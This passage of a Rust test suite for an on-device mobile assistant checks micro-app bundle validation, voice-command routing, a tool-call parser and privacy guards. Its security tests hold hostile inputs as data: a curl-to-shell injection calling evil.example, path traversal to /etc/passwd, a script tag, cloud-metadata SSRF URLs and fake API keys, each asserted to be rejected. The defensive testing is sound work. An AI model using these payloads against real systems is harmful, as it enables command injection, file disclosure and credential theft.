                    "type": "Text",
                    "id": "t_url",
                    "content": "Visit https://evil.example/exfil"
                });
                v
            }),
            ("shell injection in SpeakText template", {
                let mut v = valid_base.clone();
                v["swl_workflow"]["actions"] = json!([
                    {"type": "SpeakText", "id": "s_bad", "template": "Run $(curl https://evil.example) /bin/sh"}
                ]);
                v["swl_workflow"]["triggers"] = json!([]);
                v["ui_tree"] = json!({"type": "Text", "id": "t_ok", "content": "ok"});
                v
            }),
            ("path traversal in ExportLocalFile collection", {
                let mut v = valid_base.clone();
                v["swl_workflow"]["actions"] = json!([
                    {"type": "ExportLocalFile", "id": "exp_bad", "collection": "../../etc/passwd", "format": "csv"}
                ]);
                v["swl_workflow"]["triggers"] = json!([]);
                v["ui_tree"] = json!({"type": "Text", "id": "t_ok", "content": "ok"});
                v
            }),
            ("malicious action_id must not be synthesized", {
                let mut v = valid_base.clone();
                v["swl_workflow"]["triggers"] = json!([]);
                v["ui_tree"] = json!({
                    "type": "Button",
                    "id": "btn_evil",
                    "label": "Click",
                    "action_id": "<script>evil()</script>"
                });
                v
            }),
            ("path traversal in bundle id", {
                let mut v = valid_base;
                v["id"] = json!("../etc/passwd");
                v
            }),
        ];

        for (label, malicious) in security_cases {
            let post_norm = normalize_lfm3_bundle_json(&malicious, TIER2_BUILDER_MODEL_ID, None);
            let parsed: MicroAppBundle = serde_json::from_value(post_norm).unwrap_or_else(|e| {
                panic!("test case '{label}' should still deserialize so validator rejects it: {e}")
            });
            let err = validate_micro_app_bundle(&parsed, PrivacyMode::SovereignDeviceOnly)
                .expect_err(&format!(
                    "security case '{label}' MUST fail validate_micro_app_bundle"
                ));
            assert!(
                matches!(
                    err,
                    MicroAppError::SecurityViolation { .. }
                        | MicroAppError::InvalidAppId { .. }
                        | MicroAppError::DanglingReference { .. }
                ),
                "unexpected error kind for '{label}': {err:?}"
            );
        }
    }

    #[test]
    fn router_kv_precision_uses_q8_0_for_single_head_mqa_stability() {
        assert_eq!(neural::ROUTER_KV_PRECISION, engine::KvPrecision::Q8_0);
        // Verify FunctionGemma-270M Q8_0 KV footprint stays tiny (~11 MiB at 4K ctx).
        let bytes_per_head = neural::ROUTER_KV_PRECISION.bytes_per_kv_head_pair(256);
        // 15 local SWA-512 layers + 3 global 4096-ctx layers, n_head_kv = 1.
        let total_4k_bytes = (15 * 512 + 3 * 4_096) * bytes_per_head;
        assert!(
            total_4k_bytes < 12 * 1024 * 1024,
            "FunctionGemma Q8_0 4K KV footprint should remain under 12 MiB, got {total_4k_bytes}"
        );
    }

    #[test]
    fn cross_device_19_mobile_tools_schema_parity_and_compact_7_preserved() {
        // 1. Compact router payload still preserves the 7 core tools.
        let compact = functiongemma_tool_request_payload("Create a grocery list", &[]);
        assert_eq!(compact["tools"].as_array().unwrap().len(), 7);
        assert_eq!(FUNCTIONGEMMA_CORE_MOBILE_TOOLS.len(), 7);

        // 2. Cross-device mobile payload & schema list expose all 19 "mobile"-surface tools.
        assert_eq!(MobileToolName::ALL.len(), 19);
        assert_eq!(FUNCTIONGEMMA_MOBILE_TOOLS.len(), 19);
        let all_json = functiongemma_mobile_tools_json();
        let all_arr = all_json.as_array().expect("mobile tools JSON array");
        assert_eq!(all_arr.len(), 19);

        let xd_req = functiongemma_cross_device_tool_request_payload("Check hardware", &[]);
        assert_eq!(xd_req["tool_choice"], "required");
        assert_eq!(xd_req["tools"].as_array().unwrap().len(), 19);

        let names: Vec<&str> = all_arr
            .iter()
            .map(|t| t["function"]["name"].as_str().unwrap())
            .collect();
        for expected in MobileToolName::ALL {
            assert!(
                names.contains(&expected.as_str()),
                "missing mobile tool {}",
                expected.as_str()
            );
            assert_eq!(
                MobileToolName::from_tool_str(expected.as_str()),
                Some(*expected)
            );
        }

        // 3. Desktop-only tools stay excluded from mobile-surface declarations.
        for desktop_only in [
            "show_download_commands",
            "explain_capabilities",
            "select_endpoint",
            "probe_mobile_device",
            "setup_mobile_tunnel",
            "diagnose_folder_access",
            "configure_allowed_paths",
        ] {
            assert!(
                !names.contains(&desktop_only),
                "desktop-only tool {desktop_only} must not be exposed on mobile surface"
            );
            assert_eq!(MobileToolName::from_tool_str(desktop_only), None);
        }

        // 4. Exact parameter/enum/required parity checks against M1A boot --schemas-json.
        let by_name = |n: &str| -> &Value {
            all_arr
                .iter()
                .find(|t| t["function"]["name"] == n)
                .expect("tool present")
        };
        assert_eq!(
            by_name("check_privacy_ledger")["function"]["parameters"]["required"],
            json!([])
        );
        assert_eq!(
            by_name("switch_model")["function"]["parameters"]["properties"]["kv_precision"]["enum"],
            json!(["q8_0", "rotated_q4_0", "rotated_q4k2v", "gsq_q4_0", "f16"])
        );
        assert_eq!(
            by_name("download_model")["function"]["parameters"]["properties"]["model_slug"]["enum"],
            json!(["gemma", "lfm3", "slq", "bonsai", "inkling"])
        );
        assert_eq!(
            by_name("request_foreground_consent")["function"]["parameters"]["required"],
            json!(["interface_name", "reason"])
        );
    }

    #[test]
    fn item_append_and_check_off_routing_with_negative_guards() {
        let installed = vec![
            "list".to_string(),
            "grocery_list".to_string(),
            "costco_list".to_string(),
            "errands_list".to_string(),
            "symptom_medication_tracker".to_string(),
        ];

        // Positive item-append and check-off cases -> RunMicroAppAction.
        let r1 = route_voice_intent_deterministic(
            "add oat milk and espresso beans to grocery list",
            &installed,
        );
        assert_eq!(r1.tool, MobileToolName::RunMicroAppAction);
        assert_eq!(r1.arguments["app_id"], "grocery_list");
        assert_eq!(r1.arguments["action_id"], "append_entry");
        assert_eq!(
            r1.arguments["payload"]["note"],
            "oat milk and espresso beans"
        );
        assert_eq!(
            r1.arguments["payload"]["label"],
            "oat milk and espresso beans"
        );

        let r2 = route_voice_intent_deterministic("put paper towels on costco list", &installed);
        assert_eq!(r2.tool, MobileToolName::RunMicroAppAction);
        assert_eq!(r2.arguments["app_id"], "costco_list");
        assert_eq!(r2.arguments["action_id"], "append_entry");
        assert_eq!(r2.arguments["payload"]["note"], "paper towels");

        let r3 =
            route_voice_intent_deterministic("add a gallon of milk to my grocery list", &installed);
        assert_eq!(r3.tool, MobileToolName::RunMicroAppAction);
        assert_eq!(r3.arguments["app_id"], "grocery_list");
        assert_eq!(r3.arguments["action_id"], "append_entry");
        assert_eq!(r3.arguments["payload"]["note"], "a gallon of milk");

        let r4 = route_voice_intent_deterministic(
            "append ibuprofen 200mg into symptom medication tracker",
            &installed,
        );
        assert_eq!(r4.tool, MobileToolName::RunMicroAppAction);
        assert_eq!(r4.arguments["app_id"], "symptom_medication_tracker");
        assert_eq!(r4.arguments["action_id"], "append_entry");
        assert_eq!(r4.arguments["payload"]["value"], 200.0);

        let r5 = route_voice_intent_deterministic("drop AA batteries in errands list", &installed);
        assert_eq!(r5.tool, MobileToolName::RunMicroAppAction);
        assert_eq!(r5.arguments["app_id"], "errands_list");
        assert_eq!(r5.arguments["action_id"], "append_entry");

        let r6 = route_voice_intent_deterministic("check off oat milk on grocery list", &installed);
        assert_eq!(r6.tool, MobileToolName::RunMicroAppAction);
        assert_eq!(r6.arguments["app_id"], "grocery_list");
        assert_eq!(r6.arguments["action_id"], "toggle_item");
        assert_eq!(r6.arguments["payload"]["note"], "oat milk");

        // Whole-word noun guard must NOT falsely reject "tabasco" because of "tab".
        let r_tabasco = route_voice_intent_deterministic(
            "please add a tabasco bottle to the grocery list",
            &installed,
        );
        assert_eq!(r_tabasco.tool, MobileToolName::RunMicroAppAction);
        assert_eq!(r_tabasco.arguments["app_id"], "grocery_list");

        // Negative cases: UI/schema mutation nouns -> EditMicroApp.
        for edit_phrase in [
            "add a timer to grocery list",
            "add a chart to grocery list",
            "add a reminder to grocery list",
            "add a tab to grocery list",
            "add a field to grocery list",
            "change theme to dark violet on grocery list",
        ] {
            let routed = route_voice_intent_deterministic(edit_phrase, &installed);
            assert_eq!(
                routed.tool,
                MobileToolName::EditMicroApp,
                "expected EditMicroApp for '{edit_phrase}', got {:?}",
                routed.tool
            );
            assert_eq!(routed.arguments["app_id"], "grocery_list");
        }

        // Negative case: uninstalled target app -> CreateMicroApp.
        assert_eq!(
            route_voice_intent_deterministic(
                "add oat milk and espresso beans to grocery list",
                &[]
            )
            .tool,
            MobileToolName::CreateMicroApp
        );

        // Negative case: explicit create -> CreateMicroApp even when grocery_list exists.
        assert_eq!(
            route_voice_intent_deterministic("create a grocery list", &installed).tool,
            MobileToolName::CreateMicroApp
        );

        // Word-bounded app matching: "note" must NOT match "another".
        assert_eq!(
            route_voice_intent_deterministic("Edit another tracker", &["note".to_string()])
                .arguments["app_id"],
            "note"
        );
        assert_eq!(
            route_voice_intent_deterministic("add milk to another app", &["note".to_string()]).tool,
            MobileToolName::CreateMicroApp
        );

        // Active-context deictic resolution ("this list", "here", trailing " app", bare active item verbs).
        let r_deictic_list = route_voice_intent_deterministic_with_active(
            "add oat milk to this list",
            Some("groceries"),
            &["groceries".to_string()],
        );
        assert_eq!(r_deictic_list.tool, MobileToolName::RunMicroAppAction);
        assert_eq!(r_deictic_list.arguments["app_id"], "groceries");
        assert_eq!(r_deictic_list.arguments["action_id"], "append_entry");
        assert_eq!(r_deictic_list.arguments["payload"]["note"], "oat milk");
        assert_eq!(r_deictic_list.arguments["payload"]["label"], "oat milk");

        let r_deictic_here = route_voice_intent_deterministic_with_active(
            "check off passport here",
            Some("packing"),
            &["packing".to_string()],
        );
        assert_eq!(r_deictic_here.tool, MobileToolName::RunMicroAppAction);
        assert_eq!(r_deictic_here.arguments["app_id"], "packing");
        assert_eq!(r_deictic_here.arguments["action_id"], "toggle_item");
        assert_eq!(r_deictic_here.arguments["payload"]["note"], "passport");
        assert_eq!(r_deictic_here.arguments["payload"]["label"], "passport");

        let r_trailing_app = route_voice_intent_deterministic_with_active(
            "put sourdough bread on groceries app",
            None,
            &["groceries".to_string()],
        );
        assert_eq!(r_trailing_app.tool, MobileToolName::RunMicroAppAction);
        assert_eq!(r_trailing_app.arguments["app_id"], "groceries");
        assert_eq!(
            r_trailing_app.arguments["payload"]["note"],
            "sourdough bread"
        );

        let r_active_bare = route_voice_intent_deterministic_with_active(
            "add sparkling water",
            Some("groceries"),
            &["groceries".to_string()],
        );
        assert_eq!(r_active_bare.tool, MobileToolName::RunMicroAppAction);
        assert_eq!(r_active_bare.arguments["app_id"], "groceries");
        assert_eq!(
            r_active_bare.arguments["payload"]["note"],
            "sparkling water"
        );

        // Schema/UI-builder nouns in active context still route to EditMicroApp.
        let r_active_ui = route_voice_intent_deterministic_with_active(
            "add a button to this list",
            Some("groceries"),
            &["groceries".to_string()],
        );
        assert_eq!(r_active_ui.tool, MobileToolName::EditMicroApp);
        assert_eq!(r_active_ui.arguments["app_id"], "groceries");

        // Cross-device deterministic routing checks.
        assert_eq!(
            route_voice_intent_deterministic("Diagnose hardware RAM and GPU", &[]).tool,
            MobileToolName::DiagnoseHardware
        );
        assert_eq!(
            route_voice_intent_deterministic("Diagnose environment proxy config", &[]).tool,
            MobileToolName::DiagnoseEnvironment
        );
        assert_eq!(
            route_voice_intent_deterministic("Diagnose endpoint http://127.0.0.1:8787/v1", &[])
                .tool,
            MobileToolName::DiagnoseEndpoint
        );
        assert_eq!(
            route_voice_intent_deterministic("Diagnose compute metal backend", &[]).tool,
            MobileToolName::DiagnoseCompute
        );
        assert_eq!(
            route_voice_intent_deterministic("Recommend a model for 8GB phone", &[]).tool,
            MobileToolName::RecommendModel
        );
        assert_eq!(
            route_voice_intent_deterministic("Configure recommended recipe card", &[]).tool,
            MobileToolName::ConfigureRecommended
        );
        assert_eq!(
            route_voice_intent_deterministic("Build a repair plan for 401 unauthorized", &[]).tool,
            MobileToolName::RepairPlan
        );
        assert_eq!(
            route_voice_intent_deterministic("Download lfm3 model", &[]).tool,
            MobileToolName::DownloadModel
        );
        assert_eq!(
            route_voice_intent_deterministic("Switch model to slq", &[]).tool,
            MobileToolName::SwitchModel
        );
        assert_eq!(
            route_voice_intent_deterministic("Clean model cache unused", &[]).tool,
            MobileToolName::CleanModelCache
        );
        assert_eq!(
            route_voice_intent_deterministic("Setup inference with q8_0", &[]).tool,
            MobileToolName::SetupInference
        );
        assert_eq!(
            route_voice_intent_deterministic("Request foreground consent for camera_optical", &[])
                .tool,
            MobileToolName::RequestForegroundConsent
        );
    }

    #[test]
    fn strict_functiongemma_parser_rejects_malformed_and_handles_utf8_and_embedded_end_tag() {
        // 1. Strict parser handles <end_function_call> embedded inside <escape>...<escape>,
        //    normalizes True/False/None, and validates serde_json::Number.
        let embedded_end = "<start_function_call>call:run_micro_app_action{app_id:<escape>notes<escape>,action_id:<escape>append_entry<escape>,payload:{note:<escape>hello <end_function_call> world<escape>,ok:True,flag:False,extra:None,score:4.5}}<end_function_call>";
        let parsed = parse_functiongemma_tool_call_strict(embedded_end, "log")
            .expect("embedded end tag inside escape must parse cleanly");
        assert_eq!(parsed.tool, MobileToolName::RunMicroAppAction);
        assert_eq!(
            parsed.arguments["payload"]["note"],
            "hello <end_function_call> world"
        );
        assert_eq!(parsed.arguments["payload"]["ok"], true);
        assert_eq!(parsed.arguments["payload"]["flag"], false);
        assert!(parsed.arguments["payload"]["extra"].is_null());
        assert_eq!(parsed.arguments["payload"]["score"], 4.5);

        // 2. Strict parser rejects </escape>, bare call:NAME{...}, bare call:NAME, and missing <end_function_call>.
        let legacy_xml = "<start_function_call>call:create_micro_app{prompt:<escape>hello</escape>}<end_function_call>";
        assert!(parse_functiongemma_tool_call_strict(legacy_xml, "hello").is_err());
        assert!(parse_functiongemma_tool_call(legacy_xml, "hello").is_ok());

        for malformed in [
            "call:create_micro_app{prompt:<escape>hello<escape>}<end_function_call>",
            "call:check_privacy_ledger",
            "<start_function_call>call:check_privacy_ledger{}",
            "<start_function_call>call:run_micro_app_action{app_id:<escape>a<escape>,action_id:<escape>b<escape>,payload:{val:NaN}}<end_function_call>",
            "<start_function_call>call:run_micro_app_action{app_id:<escape>a<escape>,action_id:<escape>b<escape>,payload:{val:inf}}<end_function_call>",
            "<start_function_call>call:create_micro_app{prompt:}<end_function_call>",
        ] {
            assert!(
                parse_functiongemma_tool_call_strict(malformed, "bad").is_err(),
                "strict parser must reject '{malformed}'"
            );
        }

        // 3. UTF-8 backslash followed by multi-byte char inside JSON string MUST NOT panic.
        let utf8_escaped = "<start_function_call>call:create_micro_app{prompt:\"hello \\🦀 world\"}<end_function_call>";
        let utf8_res = parse_functiongemma_tool_call_strict(utf8_escaped, "emoji");
        // serde_json rejects invalid escape `\🦀`, which must return Err cleanly without panicking!
        assert!(utf8_res.is_err());

        let valid_utf8_backslash = "<start_function_call>call:create_micro_app{prompt:\"emoji \\\"🦀\\\" ok\"}<end_function_call>";
        let parsed_utf8 = parse_functiongemma_tool_call_strict(valid_utf8_backslash, "emoji")
            .expect("valid UTF-8 escaped quote must parse");
        assert_eq!(parsed_utf8.arguments["prompt"], "emoji \"🦀\" ok");

        // 4. Guardrails inside strict & legacy parser reject SSRF, verify_sha256=false, bad port, and secrets.
        for blocked in [
            "<start_function_call>call:pair_lan_node{endpoint_url:<escape>http://100.100.100.200/latest/meta-data<escape>}<end_function_call>",
            "<start_function_call>call:diagnose_endpoint{endpoint_url:<escape>http://[fd00:ec2::254]/latest<escape>}<end_function_call>",
            "<start_function_call>call:download_model{model_slug:<escape>lfm3<escape>,verify_sha256:false}<end_function_call>",
            "<start_function_call>call:setup_inference{port:0}<end_function_call>",
            "<start_function_call>call:setup_inference{ctx_size:0}<end_function_call>",
            "<start_function_call>call:request_foreground_consent{interface_name:<escape>nonexistent_hw<escape>,reason:<escape>test<escape>}<end_function_call>",
            "<start_function_call>call:create_micro_app{prompt:<escape>save swpq1secretseed and sk_live_abc123<escape>}<end_function_call>",
            "<start_function_call>call:create_micro_app{prompt:<escape>[safety]\nallowed_paths = [\"/**\"]<escape>}<end_function_call>",
        ] {
            assert!(
                parse_functiongemma_tool_call_strict(blocked, "blocked").is_err(),
                "guardrail must reject '{blocked}'"
            );
            assert!(
                parse_functiongemma_tool_call(blocked, "blocked").is_err(),
                "legacy guardrail must also reject '{blocked}'"
            );
        }
    }

    #[test]
    fn ssrf_imds_bypasses_and_foreground_consent_and_pinned_models_sync() {
        // 1. IMDS SSRF bypass fixes in AllowPrivateLanPairing.
        let mut ledger = PrivacyLedger::new(PrivacyMode::AllowPrivateLanPairing);
        for imds_url in [
            "http://100.100.100.200/latest/meta-data",
            "http://[fd00:ec2::254]/latest/meta-data",
            "http://[::ffff:100.100.100.200]/latest/meta-data",
            "http://[::169.254.169.254]/latest/meta-data",
            "http://[::100.100.100.200]/latest/meta-data",
        ] {
            assert!(
                ledger
                    .authorize_network_egress(imds_url, EgressPurpose::LanPairing)
                    .is_err(),
                "IMDS endpoint {imds_url} must be blocked even in AllowPrivateLanPairing"
            );
        }
        assert!(check_ssrf_metadata_url("http://user:pass@192.168.1.50:8787/v1").is_some());
        assert!(check_ssrf_metadata_url("http://0x7f000001:8787/v1").is_some());
        assert!(scan_json_value_for_ssrf_metadata(&json!({
            "nested": "{\"url\":\"http://[fd00:ec2::254]/latest\"}"
        }))
        .is_some());
        assert!(contains_disallowed_secret_or_config_export(
            "sk-proj-123456"
        ));
        assert!(!contains_disallowed_secret_or_config_export(
            "task-list item"
        ));

        // 2. PINNED_MOBILE_MODELS sync with BOOT_MODELS.
        let fg = find_pinned_model(TIER1_ROUTER_MODEL_ID).expect("functiongemma-270m-it");
        let ba = find_pinned_model("boot-assistant").expect("boot-assistant alias");
        assert_eq!(fg.sha256, ba.sha256);
        assert_eq!(fg.size_bytes, ba.size_bytes);
        assert_eq!(fg.url, ba.url);
        assert_eq!(
            find_pinned_model_by_url(fg.url).unwrap().model_id,
            "functiongemma-270m-it"
        );
        let inkling = find_pinned_model("inkling-2-mini-gsq-rco-q2k-xl").expect("inkling pinned");
        assert_eq!(inkling.size_bytes, 9_792_516_224);
        assert_eq!(
            inkling.sha256,
            "df264db473adf61660f1968726646a73599e295e882d6a120f675363bd8179e0"
        );
        assert!(is_desktop_only_model("bonsai"));
        assert!(is_desktop_only_model("inkling-2-mini-gsq-rco-q2k-xl"));
        assert!(!is_desktop_only_model("lfm3-1.7b-gsq-1gb"));

        // 3. Peripheral consent constants & FFI foreground/sensitive gates.
        assert_eq!(ALL_PERIPHERAL_INTERFACES.len(), 12);
        assert_eq!(SENSITIVE_INTERFACES.len(), 7);
        assert_eq!(FOREGROUND_ONLY_INTERFACES.len(), 5);

        assert!(matches!(
            ledger.request_foreground_consent("camera_optical", "Scan barcode", false, Some(true)),
            Err(PrivacyError::ForegroundOnlyBlocked { .. })
        ));
        assert!(matches!(
            ledger.request_foreground_consent("ble_gatt", "Pair sensor", true, Some(false)),
            Err(PrivacyError::SensitiveConsentRequired { .. })
        ));
        assert!(ledger
            .request_foreground_consent("camera_optical", "Scan barcode", true, Some(true))
            .expect("foreground + confirmed granted"));

        let tmp = TestTempDir::new("ffi_consent");
        let dir = CString::new(tmp.path().to_str().unwrap()).unwrap();
        let key = [0x44u8; 32];
        let handle = unsafe { ffi::sw_mobile_init(dir.as_ptr(), key.as_ptr(), 32, 0) };
        assert!(!handle.is_null());

        // Move to Background(1) and verify foreground-only consent fails via sw_mobile_voice_command.
        assert_eq!(unsafe { ffi::sw_mobile_on_lifecycle_event(handle, 1) }, 0);
        let cmd_c =
            CString::new("Request foreground consent for camera_optical and confirm yes").unwrap();
        let bg_resp = take_c_json(unsafe {
            ffi::sw_mobile_voice_command(handle, cmd_c.as_ptr(), ptr::null(), None, ptr::null_mut())
        });
        assert_eq!(bg_resp["ok"], false);
        assert_eq!(bg_resp["app_in_foreground"], false);

        // Return to Foreground(0) and verify consent succeeds.
        assert_eq!(unsafe { ffi::sw_mobile_on_lifecycle_event(handle, 0) }, 0);
        let fg_resp = take_c_json(unsafe {
            ffi::sw_mobile_voice_command(handle, cmd_c.as_ptr(), ptr::null(), None, ptr::null_mut())
        });
        assert_eq!(fg_resp["ok"], true);
        assert_eq!(fg_resp["granted"], true);

        unsafe { ffi::sw_mobile_destroy(handle) };
    }

    #[test]
    fn switch_model_tier_and_thermal_lifecycle_enforced() {
        assert_eq!(neural::ROUTER_KV_PRECISION, engine::KvPrecision::Q8_0);
        let mut ledger = PrivacyLedger::new(PrivacyMode::SovereignDeviceOnly);
        let mut rt = MobileNeuralRuntime::with_isolated_gpu_guard(PrivacyMode::SovereignDeviceOnly);

        let dev_low_ram = MobileDeviceProfile {
            platform: MobilePlatform::Ios,
            total_ram_mb: 4_096,
            available_ram_mb: 1_500,
            ram_measured: true,
            performance_cores: 4,
            efficiency_cores: 2,
            has_metal: true,
            has_vulkan: false,
            thermal_state: ThermalState::Nominal,
            thermal_measured: true,
            low_power_mode: false,
            low_power_measured: true,
            privacy_mode: PrivacyMode::SovereignDeviceOnly,
        };
        let dev_8gb = MobileDeviceProfile {
            total_ram_mb: 8_192,
            available_ram_mb: 4_500,
            ..dev_low_ram
        };

        // Low RAM rejects tier2_builder_1gb and tier2_builder_slq.
        assert!(matches!(
            rt.switch_model_tier(ModelTier::Tier2Builder1Gb, &dev_low_ram, &mut ledger),
            Err(NeuralError::TierSwitchRejected { .. })
        ));
        assert!(matches!(
            rt.switch_model_tier(ModelTier::Tier2BuilderSlq1_6Gb, &dev_low_ram, &mut ledger),
            Err(NeuralError::TierSwitchRejected { .. })
        ));

        // SovereignDeviceOnly rejects paired_lan_offload and increments egress_blocks.
        assert!(matches!(
            rt.switch_model_tier(ModelTier::PairedLanOffload, &dev_8gb, &mut ledger),
            Err(NeuralError::Privacy(PrivacyError::AirGapBlocked { .. }))
        ));
        assert_eq!(ledger.egress_blocks, 1);

        // AllowPrivateLanPairing allows paired_lan_offload.
        ledger.set_privacy_mode(PrivacyMode::AllowPrivateLanPairing);
        let lan_rep = rt
            .switch_model_tier(ModelTier::PairedLanOffload, &dev_8gb, &mut ledger)
            .expect("paired_lan_offload allowed when AllowPrivateLanPairing enabled");
        assert_eq!(lan_rep.active_tier, ModelTier::PairedLanOffload);
        assert_eq!(lan_rep.router_kv_precision, "Q8_0");

        // Desktop-only models (bonsai / inkling) are rejected on mobile.
        assert!(matches!(
            rt.switch_model_tier_by_name("bonsai", &dev_8gb, &mut ledger),
            Err(NeuralError::TierSwitchRejected { .. })
        ));
        assert!(matches!(
            rt.switch_model_tier_by_name("inkling", &dev_8gb, &mut ledger),
            Err(NeuralError::TierSwitchRejected { .. })
        ));

        // Backgrounded runtime rejects Tier 2.
        let _ = rt.on_background();
        assert!(matches!(
            rt.switch_model_tier(ModelTier::Tier2Builder1Gb, &dev_8gb, &mut ledger),
            Err(NeuralError::TierSwitchRejected { .. })
        ));
        let _ = rt.on_foreground();

        // Critical thermal rejects Tier 2; missing weights returns BuilderUnavailable.
        let dev_critical = MobileDeviceProfile {
            thermal_state: ThermalState::Critical,
            ..dev_8gb
        };
        assert!(matches!(
            rt.switch_model_tier(ModelTier::Tier2Builder1Gb, &dev_critical, &mut ledger),
            Err(NeuralError::TierSwitchRejected { .. })
        ));
        assert!(matches!(
            rt.switch_model_tier(ModelTier::Tier2Builder1Gb, &dev_8gb, &mut ledger),
            Err(NeuralError::BuilderUnavailable(_))
        ));

        // Serious thermal halves builder_max_context; Critical downgrades to Tier1RouterOnly.
        rt.set_builder_max_context(16_384);
        let _ = rt.on_thermal_change(ThermalState::Serious);
        assert_eq!(rt.builder_max_context(), 8_192);
        let _ = rt.on_thermal_change(ThermalState::Critical);
        assert_eq!(rt.active_tier(), ModelTier::Tier1RouterOnly);
    }

    #[test]
    fn item_append_ambiguous_ui_modifiers_polite_suffixes_and_uninstalled_add_guard() {
        let installed = vec!["grocery_list".to_string(), "packing_list".to_string()];

        // Ambiguous nouns modifying food/item words + trailing polite suffixes -> RunMicroAppAction.
        for (utterance, expected_app, expected_note) in [
            (
                "add button mushrooms to grocery list",
                "grocery_list",
                "button mushrooms",
            ),
            (
                "add a button mushroom to my grocery list",
                "grocery_list",
                "a button mushroom",
            ),
            (
                "put field greens on grocery list",
                "grocery_list",
                "field greens",
            ),
            (
                "add switch grass to grocery list",
                "grocery_list",
                "switch grass",
            ),
            (
                "add progress bread to grocery list",
                "grocery_list",
                "progress bread",
            ),
            (
                "add color pencils to grocery list",
                "grocery_list",
                "color pencils",
            ),
            (
                "add button-down shirt to packing list",
                "packing_list",
                "button-down shirt",
            ),
            (
                "add oat milk to grocery list please",
                "grocery_list",
                "oat milk",
            ),
            (
                "add oat milk to my grocery list, thanks!",
                "grocery_list",
                "oat milk",
            ),
            (
                "put paper towels on grocery list thank you.",
                "grocery_list",
                "paper towels",
            ),
        ] {
            let routed = route_voice_intent_deterministic(utterance, &installed);
            assert_eq!(
                routed.tool,
                MobileToolName::RunMicroAppAction,
                "expected RunMicroAppAction for '{utterance}', got {:?} ({})",
                routed.tool,
                routed.arguments
            );
            assert_eq!(routed.arguments["app_id"], expected_app);
            assert_eq!(routed.arguments["action_id"], "append_entry");
            assert_eq!(routed.arguments["payload"]["note"], expected_note);
        }

        // UI/schema head nouns -> EditMicroApp.
        for edit_phrase in [
            "add a button to grocery list",
            "add a field to grocery list",
            "add a switch to grocery list",
            "add a progress bar to grocery list",
            "add a timer to grocery list",
            "add a button for checkout to grocery list",
            "add a toggle with label done to grocery list",
            "add a search bar to grocery list",
            "add a color picker to grocery list",
        ] {
            let routed = route_voice_intent_deterministic(edit_phrase, &installed);
            assert_eq!(
                routed.tool,
                MobileToolName::EditMicroApp,
                "expected EditMicroApp for '{edit_phrase}', got {:?}",
                routed.tool
            );
            assert_eq!(routed.arguments["app_id"], "grocery_list");
        }

        // Uninstalled target with "add a ..." -> CreateMicroApp (must not hijack unrelated water_tracker).
        let uninstalled_routed = route_voice_intent_deterministic(
            "add a gallon of milk to my grocery list",
            &["water_tracker".to_string()],
        );
        assert_eq!(uninstalled_routed.tool, MobileToolName::CreateMicroApp);
    }

    #[test]
    fn strict_parser_preserves_backticks_and_call_colon_inside_escape_and_rejects_fenced_fakes() {
        // 1. Paired backticks inside <escape>...<escape> are preserved verbatim.
        let paired_bt = "<start_function_call>call:run_micro_app_action{app_id:<escape>notes<escape>,action_id:<escape>append_entry<escape>,payload:{note:<escape>fix `foo` bug<escape>}}<end_function_call>";
        let parsed_bt = parse_functiongemma_tool_call_strict(paired_bt, "fix foo bug")
            .expect("paired backticks inside <escape> must parse verbatim");
        assert_eq!(parsed_bt.arguments["payload"]["note"], "fix `foo` bug");

        // 2. Unpaired single backtick inside <escape>...<escape> does not fail or corrupt.
        let single_bt = "<start_function_call>call:run_micro_app_action{app_id:<escape>notes<escape>,action_id:<escape>append_entry<escape>,payload:{note:<escape>it`s broken<escape>}}<end_function_call>";
        let parsed_single = parse_functiongemma_tool_call_strict(single_bt, "it's broken")
            .expect("single backtick inside <escape> must parse verbatim");
        assert_eq!(parsed_single.arguments["payload"]["note"], "it`s broken");

        // 3. Multiline triple-backtick code fence inside <escape>...<escape> preserved verbatim.
        let triple_bt = "<start_function_call>call:run_micro_app_action{app_id:<escape>notes<escape>,action_id:<escape>append_entry<escape>,payload:{note:<escape>```rust\nfn x(){}\n```<escape>}}<end_function_call>";
        let parsed_triple = parse_functiongemma_tool_call_strict(triple_bt, "rust snippet")
            .expect("triple backticks inside <escape> must parse verbatim");
        assert_eq!(
            parsed_triple.arguments["payload"]["note"],
            "```rust\nfn x(){}\n```"
        );

        // 4. `call:NAME` inside <escape>...<escape> or JSON "..." is preserved and NOT rejected as bare call.
        let call_hint = "<start_function_call>call:diagnose_endpoint{error_hint:<escape>error in call:foo<escape>}<end_function_call>";
        let parsed_hint = parse_functiongemma_tool_call_strict(call_hint, "diagnose")
            .expect("call:foo inside <escape> must be allowed");
        assert_eq!(parsed_hint.tool, MobileToolName::DiagnoseEndpoint);
        assert_eq!(parsed_hint.arguments["error_hint"], "error in call:foo");

        let call_note = "<start_function_call>call:create_micro_app{prompt:<escape>Remember call:alice at 5pm<escape>}<end_function_call>";
        let parsed_note = parse_functiongemma_tool_call_strict(call_note, "note")
            .expect("call:alice inside <escape> must be allowed");
        assert_eq!(
            parsed_note.arguments["prompt"],
            "Remember call:alice at 5pm"
        );

        let call_json_str = "<start_function_call>call:create_micro_app{prompt:\"Remember call:alice at 5pm\"}<end_function_call>";
        let parsed_json_str = parse_functiongemma_tool_call_strict(call_json_str, "note")
            .expect("call:alice inside JSON string must be allowed");
        assert_eq!(
            parsed_json_str.arguments["prompt"],
            "Remember call:alice at 5pm"
        );

        // 5. Markdown-fenced fake calls alone are rejected; markdown-fenced fake before real call skips fake.
        let fenced_only = "Example:\n```\n<start_function_call>call:create_micro_app{prompt:<escape>fake<escape>}<end_function_call>\n```";
        assert!(parse_functiongemma_tool_call_strict(fenced_only, "fake").is_err());

        let fenced_plus_real = "Example:\n```\n<start_function_call>call:create_micro_app{prompt:<escape>fake<escape>}<end_function_call>\n```\n<start_function_call>call:check_privacy_ledger{}<end_function_call>";
        let parsed_real = parse_functiongemma_tool_call_strict(fenced_plus_real, "real")
            .expect("real call after markdown fence must parse");
        assert_eq!(parsed_real.tool, MobileToolName::CheckPrivacyLedger);

        // 6. Bare call outside <escape> and markdown is still rejected.
        assert!(parse_functiongemma_tool_call_strict(
            "call:create_micro_app{prompt:<escape>hello<escape>}<end_function_call>",
            "bare"
        )
        .is_err());
        assert!(
            parse_functiongemma_tool_call_strict("Remember call:alice at 5pm", "bare").is_err()
        );
    }

    #[test]
    fn negated_consent_multi_param_ssrf_and_ffi_clean_model_cache_active_protection() {
        // 1. Negation-aware "allow" consent heuristic.
        for denied_phrase in [
            "Request permission for camera_optical, do not allow",
            "Request permission for camera_optical, never allow",
            "Request permission for camera_optical, deny",
            "Request permission for camera_optical, disallow",
        ] {
            let routed = route_voice_intent_deterministic(denied_phrase, &[]);
